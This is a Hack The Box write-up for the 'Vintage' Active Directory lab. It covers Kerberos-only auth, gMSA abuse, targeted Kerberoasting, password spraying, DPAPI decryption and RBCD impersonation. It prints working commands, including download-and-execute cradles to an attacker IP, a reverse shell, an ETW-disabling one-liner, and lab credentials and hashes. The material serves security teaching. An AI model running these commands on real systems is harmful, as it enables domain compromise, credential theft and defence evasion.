---
layout: writeup
title: "Vintage"
subtitle: "A Kerberos-only domain, a pre-created computer account, and a chain of ACL abuse that ends in RBCD."
description: "A Hack The Box hard-difficulty Windows AD machine. Covers Kerberos-only authentication, pre-created computer accounts, gMSA abuse, targeted Kerberoasting, AMSI/ETW bypass, DPAPI credential decryption, and RBCD, with each step explained."
permalink: /writeups/vintage/
date: 2026-12-06
platform: Hack The Box
os: Windows
difficulty: Hard
tags: [Active Directory, Kerberos, gMSA, DPAPI, RBCD, AMSI, ACL Abuse]
---

## Introduction

Vintage is a hard-difficulty Windows machine built around an assumed breach scenario. We start with a low-privileged domain user, and the goal is to get Administrator-level access on the domain controller.

Three things make this box different from a typical AD machine:

1. **NTLM is disabled.** Every authentication has to use Kerberos, which means our tools need a correctly configured Kerberos environment.
2. **There is no AD CS.** The usual certificate-based paths are not available, so the escalation relies on ACLs, delegation, and credentials.
3. **Defender and AMSI are active.** Common tools like `RunasCs.exe` get blocked, so we need to bypass AMSI and ETW before running PowerShell tooling.

The attack path looks like this:

```
P.Rosa (given)
  └─ pre-created computer account FS01$ (password = "fs01")
       └─ ReadGMSAPassword → gMSA01$ NT hash
            └─ GenericWrite on ServiceManagers → re-enable svc_sql, set SPN
                 └─ Kerberoast svc_sql → cracked password reused by C.Neri
                      └─ WinRM as C.Neri → AMSI/ETW bypass → interactive shell
                           └─ DPAPI-protected credential for c.neri_adm
                                └─ c.neri_adm adds FS01$ to DelegatedAdmins
                                     └─ RBCD on DC01 → impersonate L.Bianchi_adm
```

---

## Recon

### Setting Up Hosts

Start by pointing the names we'll use at the target. Kerberos depends on hostnames, so an IP alone is not enough.

```bash
echo '10.129.231.205 DC01.vintage.htb DC01 vintage.htb' | sudo tee -a /etc/hosts
```

**Why:** Kerberos builds service names from hostnames (for example `cifs/dc01.vintage.htb`). If the name in the ticket does not match the name we connect to, authentication fails. Adding the names to `/etc/hosts` makes the resolution explicit.

### Nmap

```bash
nmap -sVC --version-all -T4 -Pn -vv -oA nmap/full_tcp_scan -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 vintage.htb
```

| Port | Protocol | State | Service | Version / Description |
|------|----------|-------|---------|-----------------------|
| 53 | TCP | Open | DNS | Simple DNS Plus |
| 88 | TCP | Open | Kerberos | Microsoft Windows Kerberos |
| 135 | TCP | Open | MSRPC | Microsoft Windows RPC |
| 139 | TCP | Open | NetBIOS-SSN | Microsoft Windows NetBIOS Session Service |
| 389 | TCP | Open | LDAP | Lightweight Directory Access Protocol |
| 445 | TCP | Open | SMB | Microsoft Directory Services (tentative) |
| 464 | TCP | Open | Kpasswd5 | Kerberos Password Change (tentative) |
| 593 | TCP | Open | NCACN_HTTP | Microsoft Windows RPC over HTTP 1.0 |
| 636 | TCP | Open | TCPWrapped | Expected LDAPS |
| 3268 | TCP | Open | LDAP | Global Catalog |
| 3269 | TCP | Open | TCPWrapped | Expected Global Catalog over SSL/TLS |
| 5985 | TCP | Open | HTTP / WinRM | Microsoft HTTPAPI httpd 2.0 |

**What this tells us:** Ports 88, 389, and 445 together mean this is a domain controller. Port 5985 (WinRM) is interesting because it gives us a remote shell once we have valid credentials and the right group membership. Port 464 (kpasswd) is Kerberos password change, which is one more sign that Kerberos is central here.

### Checking the Authentication Method

```bash
nxc smb 10.129.231.205
```

```
SMB  10.129.231.205  445  dc01  [*] x64 (name:dc01) (domain:vintage.htb) (signing:True) (SMBv1:None) (NTLM:False)
```



**Explanation:** `NTLM:False` means the domain controller will not accept NTLM authentication. Any tool that falls back to NTLM will fail. Here's what that looks like when you try anyway:

```bash
nxc smb 10.129.231.205 -u P.Rosa -p 'Rosaisbest123'
# [-] 10.129.231.205\P.Rosa:Rosaisbest123 STATUS_NOT_SUPPORTED
```

So from here on, every command uses `-k` (Kerberos) and needs a valid ticket.

---

## Initial Access: P.Rosa

We are given the credentials `P.Rosa:Rosaisbest123`. This is the assumed-breach starting point.

### Step 1: Generate a krb5 Config

Kerberos clients need to know which realm the domain uses and which KDC to contact. That information lives in `/etc/krb5.conf`.

```bash
sudo nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --generate-krb5-file /etc/krb5.conf
export KRB5_CONFIG=/etc/krb5.conf
```


**Why:** Without this file, tools cannot find the Kerberos realm `VINTAGE.HTB`, and they fail with realm errors like `KDC_ERR_WRONG_REALM`. NetExec generates the file from what the domain controller reports, so we don't have to write it by hand.

**Note:** If you get `KRB_AP_ERR_SKEW` at this stage, your clock is out of sync with the DC. Kerberos allows only about five minutes of difference. Sync to the DC with `sudo ntpdate -u 10.129.231.205`, or with your own time-sync script.

### Step 2: Request a TGT

```bash
sudo nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --generate-tgt /tmp/p.rosa.ccache
export KRB5CCNAME=/tmp/p.rosa.ccache
```


**Why:** A TGT (Ticket-Granting Ticket) is the proof that we authenticated to the domain. Every later request uses it, so we don't send the password again. `KRB5CCNAME` tells Kerberos-aware tools where to find the ticket.

### Step 3: RID Brute Force for Usernames

```bash
nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --rid-brute | awk '/SidTypeUser/ {split($6,a,"\\"); print a[2]}' > users.txt
```


**Why:** Each domain object has a Relative Identifier (RID) appended to the domain SID. Any authenticated user can request the object for each RID, so `--rid-brute` enumerates the whole user list without needing LDAP read rights. We have read access to IPC$, which is what makes it work here.

The `awk` pipeline keeps only the user entries and prints the username.

Remove the Administrator and computer accounts from the list and review what's left:

```bash
cat users.txt
```

```
Administrator
Guest
krbtgt
DC01$
gMSA01$
FS01$
M.Rossi
R.Verdi
L.Bianchi
G.Viola
C.Neri
P.Rosa
svc_sql
svc_ldap
svc_ark
C.Neri_adm
L.Bianchi_adm
```


**Why remove them:** Accounts ending in `$` are computer accounts, and built-in accounts like Administrator and krbtgt aren't useful for password spraying. Keeping the list to real users makes spraying cleaner.

---

## Pre-Created Computer Account: FS01$

### What a Pre-Created Computer Account Is

When an admin creates a computer object and ticks "Assign this computer account as a pre-Windows 2000 computer", the domain sets the password from the computer's name. The rule is:

- Password = the lowercase computer name, without the trailing `$`.

Normally, machine account passwords are long, random, and rotated automatically. A pre-created account skips that. The [TrustedSec writeup on pre-created computer accounts](https://www.trustedsec.com/blog/diving-into-pre-created-computer-accounts) explains the details.

The group that causes this is **Pre-Windows 2000 Compatible Access**. Its members include `Authenticated Users`, so any domain user can see the accounts in it.

![BloodHound showing FS01 in the PRE-WINDOWS 2000 COMPUTERS group](/assets/writeups/vintage/img-002-005.png)

### Step 4: Test the Default Password

`FS01$` is in that group, so its password should be `fs01`:

```bash
nxc smb 10.129.231.205 -u 'FS01$' -p fs01 -k
```

```
SMB  10.129.231.205  445  dc01  [+] vintage.htb\FS01$:fs01
```

![alt text](image.png)

**Why:** The `[+]` confirms that the password works. This is the first real foothold past the given account, and it's the key to the rest of the box.

**Tip:** Any time you find a computer account in a pre-Windows 2000 group, test `<computername-lowercase>` as the password before anything else. It's a free check.

---

## Abusing the gMSA: gMSA01$

### What a gMSA Is

A Group Managed Service Account (gMSA) is an AD account whose password is generated and rotated by the domain. Services use gMSAs so no human ever knows or types the password. Only the principals listed in the gMSA's `msDS-GroupMSAMembership` attribute can read it.

Here, the `DOMAIN COMPUTERS` group has `ReadGMSAPassword` over `GMSA01$`. Since `FS01$` is a member of that group, it can read the gMSA's password.


### Step 5: Read the gMSA Password

The ldeep tool reads the gMSA password from LDAP using our `FS01$` ticket. First, get a TGT for `FS01$`:

```bash
getTGT.py -dc-ip 10.129.231.205 'vintage.htb/FS01$:fs01'
export KRB5CCNAME="FS01$.ccache"
```

Then read the gMSA:

```bash
ldeep ldap -k -d vintage.htb -s ldap://dc01.vintage.htb gmsa
```

```
gMSA01$:nthash:<NT hash>
gMSA01$:aes128-cts-hmac-sha1-96:<key>
gMSA01$:aes256-cts-hmac-sha1-96:<key>
gMSA01$:reader:Domain Computers (group)
```

**The NT hash in our lab instance:**

```
c2a62f7969f0355adac95b40dda45d13
```

**Explanation:** The `reader` line shows which principal can read the password. The NT hash is the value we use for pass-the-hash authentication, so we don't need to know the plaintext password.

> **Note:** The lab screenshot for this step doesn't show the exact command used. The `ldeep` method above is the one used in the reference writeup. Use your own hash from your own output, because the value changes between machine instances.

Validate the hash:

```bash
nxc smb 10.129.231.205 -u 'gMSA01$' -H c2a62f7969f0355adac95b40dda45d13 -k
```

**Why check it:** A hash that doesn't authenticate is wasted time. Validating now tells you the next step will work.

---

## ServiceManagers and svc_sql

### Step 6: Add the gMSA to ServiceManagers

BloodHound shows `GMSA01$` has `GenericWrite` over the `ServiceManagers` group.

**What GenericWrite means:** It lets you write most attributes on the target object, and for a group that includes the `member` attribute. That means you can add yourself to the group.


```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k add groupMember "ServiceManagers" 'gmsa01$'
```

```
[+] gmsa01$ added to ServiceManagers
```


**Why this works:** `ServiceManagers` has `GenericAll` over `svc_sql`, so membership in that group gives us control of `svc_sql`.

### Step 7: Request a New TGT

Group membership is stored in the ticket when it's issued. Our old ticket doesn't include `ServiceManagers`, so we request a new one.

```bash
nxc smb 10.129.231.205 -u 'gmsa01$' -H c2a62f7969f0355adac95b40dda45d13 -k --generate-tgt /tmp/gmsa01.ccache2
export KRB5CCNAME=/tmp/gmsa01.ccache2.ccache
```

**Lesson:** After any group change, get a fresh ticket. The old one still has the old membership.

---

## Targeted Kerberoasting: svc_sql

### Why svc_sql Is Interesting

BloodHound shows `svc_sql` is disabled. A disabled account can't log in, so we can't use it directly. It's still useful for two reasons:

1. We have `GenericAll` over it through `ServiceManagers`.
2. Service accounts often have weak passwords, and they can be Kerberoasted if they have an SPN.


**Kerberoasting** means requesting a service ticket for an account that has an SPN. The ticket is encrypted with the account's password hash, so we can crack it offline. **Targeted Kerberoasting** means we add an SPN to an account that doesn't have one, roast it, and then remove the SPN again.

### Step 8: Re-enable the Account

`ACCOUNTDISABLE` is a flag in `userAccountControl`. Removing it turns the account back on.

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k remove uac svc_sql -f ACCOUNTDISABLE
```

```
[+] ['ACCOUNTDISABLE'] property flags removed from svc_sql's userAccountControl
```

### Step 9: Set an SPN

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k set object svc_sql servicePrincipalName -v 'HTTP/vintage.htb'
```

```
[+] svc_sql's servicePrincipalName has been updated
```

**Why:** Kerberos only issues service tickets for objects that have an SPN. Without one, there's nothing to roast.

### Step 10: Kerberoast

```bash
nxc ldap 10.129.231.205 -u 'gmsa01$' -H c2a62f7969f0355adac95b40dda45d13 -k --kerberoasting krb.txt
```

The output includes a `$krb5tgs$23$*svc_sql$VINTAGE.HTB$...` hash, saved to `krb.txt`.

**Note:** The lab screenshot shows the flag as `--kerberoast`. NetExec uses `--kerberoasting`. Check it against your own terminal.

**Why the hash is crackable:** The `23` in the hash means RC4, the encryption type that uses the NT hash of the password as its key. Offline cracking tests candidate passwords against the hash until one decrypts it.

### Step 11: Crack the Hash

```bash
hashcat -m 13100 krb.txt /opt/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

**Breaking this down:**
- `-m 13100` is the hashcat mode for Kerberos 5 TGS-REP etype 23 (Kerberoast).
- `rockyou.txt` is the wordlist.
- `best64.rule` mutates each word (capitalization, appended digits, and so on), which catches many simple passwords.

**Result:** `svc_sql:Zer0the0ne`

> **Note:** The lab screenshot doesn't show the wordlist. The command above uses the same wordlist and rule set as the reference writeup.

### Step 12: Restore svc_sql (Optional but Good Practice)

If you want to clean up, put the disabled flag back. The house-cleaning section at the end covers this.

### Step 13: Password Spray

We now have a password. The next question is whether anyone else reuses it.

```bash
nxc smb 10.129.231.205 -u users.txt -p 'Zer0the0ne' -k --continue-on-success
```

```
SMB  10.129.231.205  445  dc01  [+] vintage.htb\C.Neri:Zer0the0ne
SMB  10.129.231.205  445  dc01  [+] vintage.htb\svc_sql:Zer0the0ne
```


**Why it's safe to spray here:** Check the lockout policy first. A threshold of `0` means accounts never lock out. The reference writeup found this in the domain policy:

```
lockoutThreshold: 0
```

**How to read the output:**
- `[+]` means the password works.
- `KDC_ERR_PREAUTH_FAILED` means the password is wrong.
- `--continue-on-success` keeps the spray running after the first hit.

**Result:** `C.Neri` shares the password.

---

## Shell as C.Neri

### Why C.Neri Matters

`C.Neri` is in the **Remote Management Users** group, which allows WinRM logins.


### Step 14: Get a TGT and Connect with Evil-WinRM

```bash
getTGT.py -dc-ip 10.129.231.205 'vintage.htb/C.Neri:Zer0the0ne'
export KRB5CCNAME=C.Neri.ccache
evil-winrm -i dc01.vintage.htb -r vintage.htb
```

**Explanation:** `-r` sets the Kerberos realm, and `-i` sets the host. Evil-WinRM uses the ticket in `KRB5CCNAME` because we don't have NTLM.

**What you get:** A WinRM session as `C.Neri`. Evil-WinRM logs in as a network logon, so the shell is not fully interactive. That matters for the next steps.

---

## Defender, AMSI, and ETW

### Why Tools Get Blocked

Three layers are in play:

- **Windows Defender** scans files on disk and in memory when they're executed.
- **AMSI (Antimalware Scan Interface)** lets PowerShell, .NET, and other hosts send script content to Defender before running it.
- **ETW (Event Tracing for Windows)** sends telemetry to EDR tools, including PowerShell Script Block Logging.

`RunasCs.exe` is a known binary, so Defender catches it on upload:

```
Program 'RunasCs.exe' failed to run: Operation did not complete successfully because the file contains a virus or potentially unwanted software
```

**Our approach:** Use `Invoke-RunasCs`, the PowerShell version, which runs in memory. But first we need AMSI bypassed, or PowerShell will refuse to load it.

### Background

- **AMSI** can be bypassed by forcing `amsiInitFailed()` to return true, and patching `AmsiScanBuffer()` in `amsi.dll` and `clr.dll`.
- **ETW** can be disabled in the current process by setting the internal `m_enabled` field of `System.Diagnostics.Eventing.EventProvider` to `0`.
- At the PowerShell level, Matt Graeber's reflection method bypasses AMSI. After that, other scripts run without obfuscation.

The PowerShell payload comes from [amsi.fail](https://amsi.fail), because the Defender version on this machine is outdated. More payloads are in the [S3cur3Th1sSh1t](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

> **Note:** The encoded payload isn't reproduced here. Generate your own at amsi.fail, since copying a public payload verbatim gets it signatured.

Just go to amsi.fail and generate an encoded payload and paste it in evil-winrm

### Step 15: Patch AMSI in .NET

`Invoke-RunasCs` still fails until AMSI is also bypassed at the .NET level. That's because the script loads an embedded .NET assembly, and AMSI scans that too. The error looks like this:

```
Exception calling "Load" with "1" argument(s): "Could not load file or assembly ... An attempt was made to load a program with an incorrect format."
```

For CLR patching refer to this https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell?tab=readme-ov-file#Patching-Clr

Patch `AmsiScanBuffer` in `clr.dll` by pulling a script from your attacker machine:

```powershell
PS C:\Windows\system32> iex (new-object net.webclient).DownloadString('http://10.10.14.148:80/amsi_clr.txt')
```

**Important:** Save the script with a `.txt` extension. If you save it as `.ps1`, Defender flags it immediately. The script takes a while to run, so wait for it to finish.


```powershell
iex (new-object net.webclient).DownloadString('http://10.10.14.148/InvokeRunasCs.ps1'); Invoke-RunasCs -Username "C.Neri" -Password "Zer0the0ne" -
Domain vintage.htb -Command powershell.exe -Remote 10.10.14.148:9001 -
ForceProfile

```

Use a web cradle and setup your netcat as well , steps are listed below as well
![alt text](image-1.png)



---

## Interactive Shell with Invoke-RunasCs

### Why We Need an Interactive Shell

Evil-WinRM's shell is limited. Some commands fail, and anything that needs an interactive logon token won't work. `Invoke-RunasCs` runs a process under another set of credentials with logon type 9 (NewCredentials), which gives a full interactive token.

### Step 16: Start the Listener and Web Server

On the attacker machine:

```bash
python3 -m http.server 80
rlwrap nc -lvnp 9001
```

**Why these:** `http.server` serves the PowerShell scripts. `nc` catches the reverse shell. `rlwrap` gives you command history and arrow keys in the listener.

### Step 17: Launch Invoke-RunasCs

From the Evil-WinRM session:

```powershell
iex (new-object net.webclient).DownloadString('http://10.10.14.148/Invoke-RunasCs.ps1'); Invoke-RunasCs -Username "C.Neri" -Password "Zer0the0ne" -Domain vintage.htb -Command powershell.exe -Remote 10.10.14.148:9001 -ForceProfile
```

**Breaking it down:**
- `iex (new-object net.webclient).DownloadString(...)` loads the script into memory.
- `-Remote 10.10.14.148:9001` sends the new process's output to our listener.
- `-ForceProfile` loads the user's profile, so the environment looks normal.

![Invoke-RunasCs launched from Evil-WinRM, and the listener receiving the shell]

**Result:** A fully interactive PowerShell as `C.Neri` on your listener.

---

## Stored Credentials and DPAPI

### Step 18: Look for Stored Credentials

```powershell
cmdkey /list
```

```
Currently stored credentials:

    Target: WindowsLive:target=virtualapp/didlogical
    Type: Generic
    User: 02eicexxucchzqre
    Local machine persistence

    Target: LegacyGeneric:target=admin_acc
    Type: Generic
    User: vintage\c.neri_adm
```


**Why this matters:** `LegacyGeneric:target=admin_acc` stores a credential for `c.neri_adm`. Windows Credential Manager stores these, and the password is encrypted with DPAPI.

### What DPAPI Is

DPAPI (Data Protection API) encrypts secrets using a key derived from the user's password. The key lives in a **master key file** under `AppData\Roaming\Microsoft\Protect\<SID>`. If you know the user's password, you can decrypt the master key, and then decrypt anything protected by it.

That's the path here: we know C.Neri's password, so we can decrypt C.Neri's master key, and then decrypt the credential.

### Step 19: Find the Master Key and Credential Files

List the Protect folder:

```powershell
ls -Force C:\Users\C.Neri\AppData\Roaming\Microsoft\Protect\S-1-5-21-4024337825-2033394866-2055507597-1115
```

![Protect folder listing and base64 output]

The `Preferred` file tells DPAPI which master key is current. The master key files are GUID-named files in the same folder.

Next, find the credential file. It sits in one of the Credentials folders:

```powershell
ls -fo -r -file $env:AppData\Microsoft\Credentials\
ls -fo -r -file $env:LocalAppData\Microsoft\Credentials\
```

Note the file with the `LegacyGeneric:target=admin_acc` credential. The file name is a hash, so match it against your `cmdkey` output.

**Why both folders:** Roaming and Local credentials are stored separately. Checking both avoids missing one.

### Step 20: Transfer the Files

The files are binary, so base64-encode them in the shell and decode on the attacker machine.

```powershell
[Convert]::ToBase64String((Get-Content -Path "C:\Users\C.Neri\AppData\Roaming\Microsoft\Protect\S-1-5-21-4024337825-2033394866-2055507597-1115\Preferred" -Encoding Byte))
```

On Kali, decode each file:

```bash
echo '<base64 of Preferred>' | base64 -d > Preferred
echo '<base64 of 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b>' | base64 -d > 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b
echo '<base64 of 4dbf04d8-529b-4b4c-b4ae-8e875e4fe847>' | base64 -d > 4dbf04d8-529b-4b4c-b4ae-8e875e4fe847
```

![Decoding the files on Kali]

> **Note:** The master key GUID in the lab screenshots is `99cf4a1a-...`, but the reference writeup shows `99cf41a3-...`. Check the GUID against your own directory listing.

### Step 21: Decrypt the Master Key

```bash
impacket-dpapi masterkey -file 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b -sid S-1-5-21-4024337825-2033394866-2055507597-1115 -password Zer0the0ne
```

```
Decrypted key with User Key (MD4 protected)
Decrypted key: 0xf8901b2125dd10209da9f66562df2e68e89a48cd0278b48a37f510df01418e68b283c61707f3935662443d81c0d352f1bc8055523bf65b2d763191ecd4e525a
```

![impacket-dpapi masterkey output]

**Breaking it down:**
- `masterkey` tells impacket to decrypt a master key file.
- `-sid` is the user's SID, which is part of the key derivation.
- `-password` is C.Neri's password. DPAPI derives the key from it.

The second master key (`4dbf04d8-...`) decrypts the same way, but the credential uses the first one.

![impacket-dpapi masterkey output for the second key]

### Step 22: Decrypt the Credential

```bash
impacket-dpapi credential -file <credential file> -key 0xf8901b2125dd10209da9f66562df2e68e89a48cd0278b48a37f510df01418e68b283c61707f3935662443d81c0d352f1bc8055523bf65b2d763191ecd4e525a
```

```
[CREDENTIAL]
LastWritten : 2024-06-07 15:08:23+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000001 (CRED_TYPE_GENERIC)
Target      : LegacyGeneric:target=admin_acc
Username    : vintage\c.neri_adm
Unknown     : Uncr4ck4bl3P4ssW0rd0312
```

![impacket-dpapi credential output]

**Result:** `c.neri_adm:Uncr4ck4bl3P4ssW0rd0312`

> **Note:** Replace `<credential file>` with the file you found in Step 19. The `-key` value wraps across lines in some terminals, so check it against your output.

Validate the credential:

```bash
nxc smb 10.129.231.205 -u 'c.neri_adm' -p 'Uncr4ck4bl3P4ssW0rd0312' -k
```

---

## Privilege Path: c.neri_adm to DelegatedAdmins

### What We Have

BloodHound shows `c.neri_adm` has `GenericWrite` and `AddSelf` over `DelegatedAdmins`, and that group has `AllowedToAct` on DC01.


**What AllowedToAct means:** The DC has `msDS-AllowedToActOnBehalfOfOtherIdentity` set, and that attribute lists which accounts can delegate to DC01 through RBCD. `DelegatedAdmins` is on that list, so anyone in the group can impersonate users to DC01.

**Important:** That attribute is already set on DC01 in this lab, so we don't need to configure RBCD ourselves. We only need to become a member of the group.

### Step 23: Check Group Membership

Trying to add `c.neri_adm` to the group fails, because it's already a member. The lab writeup skipped this check and hit the error:

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u c.neri_adm -p 'Uncr4ck4bl3P4ssW0rd0312' -k add groupMember DelegatedAdmins c.neri_adm
```

```
entryAlreadyExists ... The specified account name is already a member of the group.
```

![bloodyAD error showing existing membership]

**Lesson:** Check membership before adding. The `entryAlreadyExists` error is harmless, but it tells you the group membership is already in place.

### Step 24: Add FS01$ to DelegatedAdmins

RBCD only works for accounts that Kerberos can treat as a service. That means a computer account or an account with an SPN. `FS01$` is a computer account, and we know its password, so we add it to the group:

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u c.neri_adm -p 'Uncr4ck4bl3P4ssW0rd0312' -k add groupMember DelegatedAdmins 'FS01$'
```

```
[+] FS01$ added to DelegatedAdmins
```

**Result:** `FS01$` now has the delegation right to DC01.

---

## RBCD Attack

### What RBCD Is

Resource-Based Constrained Delegation lets a resource (DC01 in this case) decide which accounts may act on behalf of other users to it. The configuration lives in `msDS-AllowedToActOnBehalfOfOtherIdentity` on DC01.

The Kerberos mechanism that makes it work is:

- **S4U2Self:** The attacker's service account (`FS01$`) asks the KDC for a service ticket to itself, on behalf of a user we pick (for example `L.Bianchi_adm`). This doesn't require the user's password.
- **S4U2Proxy:** That ticket is then exchanged for a service ticket to DC01 (for example `cifs/DC01.vintage.htb`), again on behalf of the same user.

If both steps work, we hold a valid service ticket for DC01 that says the user is `L.Bianchi_adm`.

### Step 25: Get a TGT for FS01$

```bash
getTGT.py -dc-ip 10.129.231.205 'vintage.htb/FS01$:fs01'
export KRB5CCNAME='FS01$.ccache'
```

Or with `kinit`:

```bash
kinit -f 'fs01$'
klist
```

![FS01$ added to DelegatedAdmins, kinit/klist, and getST for Administrator]

### Step 26: Try Administrator First

```bash
getST.py -spn 'cifs/dc01.vintage.htb' -altservice 'HTTP/dc01.vintage.htb' -impersonate Administrator vintage.htb/'fs01$':'fs01'
export KRB5CCNAME=Administrator@HTTP_dc01.vintage.htb@VINTAGE.HTB.ccache
```

**What happened:** Passing this ticket didn't work in the lab, so the path went to another privileged account.

**Why the method works in principle:** `getST.py` runs S4U2Self and S4U2Proxy for you. The `-altservice` option changes the service class on the returned ticket to the one you need.

### Step 27: Impersonate L.Bianchi_adm

`L.Bianchi_adm` is a Domain Admin in this lab. We request a ticket on their behalf:

```bash
getST.py -spn 'cifs/DC01.vintage.htb' -impersonate 'L.Bianchi_adm' 'vintage.htb/fs01$:fs01' -k
export KRB5CCNAME=L.Bianchi_adm@cifs_DC01.vintage.htb@VINTAGE.HTB.ccache
```

![getST for L.BIANCHI_ADM and the evil-winrm session]

**Why not Administrator:** The reference writeup tried Administrator through the WMI and SMB path and got `STATUS_LOGON_TYPE_NOT_GRANTED`. That error means the account doesn't have the logon right for the type requested. Impersonating `L.Bianchi_adm` avoids the restriction.

### Step 28: Get a Shell on DC01

```bash
evil-winrm -i dc01.vintage.htb -r vintage.htb
```

```
*Evil-WinRM* PS C:\Users\L.Bianchi_adm\Documents>
```

**Result:** WinRM shell on DC01 as `L.Bianchi_adm`.

> **Note:** The RBCD step doesn't need any attribute-setting command, because `DelegatedAdmins` already has `AllowedToAct` on DC01 in this lab. If you see a different state on your instance, the setup may require the `msDS-AllowedToActOnBehalfOfOtherIdentity` change instead.

---

## Post-Exploitation (Optional)

With Domain Admin access, you can dump the domain's secrets. This is optional because the goal of the box is to get the flags, and dumping every hash isn't needed for that.

```bash
KRB5CCNAME=L.Bianchi_adm@cifs_DC01.vintage.htb@VINTAGE.HTB.ccache nxc smb dc01.vintage.htb --use-kcache -M ntdsutil
```

**Why it's listed:** It shows what the access means. Once you have DC replication or NTDS access, every account in the domain is exposed. That's why the lab expects you to stop at proof of access in a real engagement.

---

## House Cleaning

A real engagement removes everything you added. Undo each change in reverse order:

```bash
bloodyAD --host dc01.vintage.htb -d vintage.htb -u 'c.neri_adm' -p 'Uncr4ck4bl3P4ssW0rd0312' -k remove groupMember 'DelegatedAdmins' 'FS01$'
bloodyAD --host dc01.vintage.htb -d vintage.htb -u 'gMSA01$' -p 'c2a62f7969f0355adac95b40dda45d13' -k -f rc4 remove groupMember 'ServiceManagers' 'gMSA01$'
bloodyAD --host dc01.vintage.htb -d vintage.htb -u 'gMSA01$' -p 'c2a62f7969f0355adac95b40dda45d13' -k -f rc4 add uac 'svc_sql' -f 'ACCOUNTDISABLE'
```

**Why:** Leftover group memberships and re-enabled accounts are security findings the client needs to know about and fix.

---

## Bypass AMSI & Disable ETW Manually

This section is the reference for the manual method, without evil-winrm's built-in `Bypass-4MSI` command.

### Step 1: AMSI at the PowerShell Level

AMSI can be bypassed by reflection. Matt Graeber's method uses reflection to set the internal `amsiInitFailed` flag. The payload is generated from amsi.fail. Paste your own into the Evil-WinRM session.

### Step 2: Disable ETW

Once AMSI is bypassed, disable ETW in the current process so Script Block Logging doesn't record what you run next:

```powershell
[Reflection.Assembly]::LoadWithPartialName('System.Core').GetType('System.Diagnostics.Eventing.EventProvider').GetField('m_enabled','NonPublic,Instance').SetValue([Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static').GetValue($null),0)
```

**Breaking it down:** The command uses reflection to reach the private `m_enabled` field of the ETW event provider, and sets it to `0`. That turns off the provider for the current process only.

### Step 3: Patch AMSI in .NET

As covered in Step 15 of the main chain, patch `clr.dll`:

```powershell
iex (new-object net.webclient).DownloadString('http://10.10.14.148:80/amsi_clr.txt')
```

Then `Invoke-RunasCs` can load its embedded assembly.

---

## Attack Path Summary

```
P.Rosa (given creds)
  │
  │  Kerberos-only domain → krb5.conf + TGT
  │  RID brute → users.txt
  ▼
FS01$ : fs01          (pre-created computer account, Pre-Windows 2000 group)
  │
  │  ReadGMSAPassword
  ▼
gMSA01$ NT hash       (c2a62f7969f0355adac95b40dda45d13)
  │
  │  GenericWrite on ServiceManagers → re-enable svc_sql, set SPN
  ▼
Kerberoast svc_sql → cracked: Zer0the0ne
  │
  │  Password spray → C.Neri (Remote Management Users)
  ▼
WinRM as C.Neri → AMSI/ETW bypass → Invoke-RunasCs (interactive)
  │
  │  cmdkey → DPAPI master key → credential decrypt
  ▼
c.neri_adm : Uncr4ck4bl3P4ssW0rd0312
  │
  │  GenericWrite / AddSelf on DelegatedAdmins
  │  Add FS01$ to DelegatedAdmins
  ▼
RBCD via S4U2Self + S4U2Proxy (cifs/DC01)
  │
  ▼
L.Bianchi_adm → WinRM on DC01
```

---


## How AMSI and ETW work on Windows, why the bypasses in the Vintage box work, why each one is needed, and how defenders can detect them.

Why this matters on Vintage

Vintage stops us at two points. Once we have a WinRM shell as C.Neri, we want a fully interactive session so we can run the DPAPI steps. The obvious tool for that is RunasCs.exe, and it fails on upload:

Program 'RunasCs.exe' failed to run: Operation did not complete successfully because the file contains a virus or potentially unwanted software

That's Defender scanning the file on disk. The fallback is Invoke-RunasCs, the PowerShell version, which runs in memory. It also fails, because the script is scanned before it runs:

This script contains malicious content and has been blocked by your antivirus software.
ScriptContainedMaliciousContent

That's AMSI. Even after AMSI is bypassed at the PowerShell level, loading the script's embedded .NET assembly fails with a format error. That's AMSI again, one layer deeper in the .NET runtime.

So the box has three protections in the way: an on-disk scanner, an in-memory script scanner (AMSI), and telemetry (ETW). This write-up covers the second and third, since they're the parts that the PowerShell session interacts with directly.

The Layers

Before going into the bypasses, it helps to see where each protection sits.

Evil-WinRM / PowerShell session
  │
  ├─ PowerShell host (System.Management.Automation)
  │     ├─ Script Block Logging → ETW (Microsoft-Windows-PowerShell provider)
  │     └─ AMSI scan of each script block → amsi.dll → Defender
  │
  ├─ .NET runtime (clr.dll)
  │     └─ Assembly.Load → AMSI scan of the loaded bytes → amsi.dll → Defender
  │
  └─ .NET event tracing (System.Diagnostics.Eventing.EventProvider) → ETW

There are two different questions the protections ask:

AMSI asks, "Is this content malicious?" It gets the content before it runs and can block it.
ETW asks, "What happened?" It records events for analysis. It doesn't block anything by itself, but EDR tools use the events.

A bypass for AMSI makes the content run unchecked. A bypass for ETW makes the activity invisible to tools that read events. They do different jobs, and the order we apply them matters.

How AMSI Works

The Antimalware Scan Interface is a Windows API that lets a host application hand content to the registered antivirus engine. The engine returns a verdict, and the host decides whether to proceed.

The sequence for a PowerShell script block looks like this:

PowerShell prepares to run a script block.
It calls into amsi.dll through the AMSI API, passing the script text.
amsi.dll forwards the buffer to the registered provider, which is Defender.
Defender returns a result. If it's malicious, PowerShell throws the error we saw.

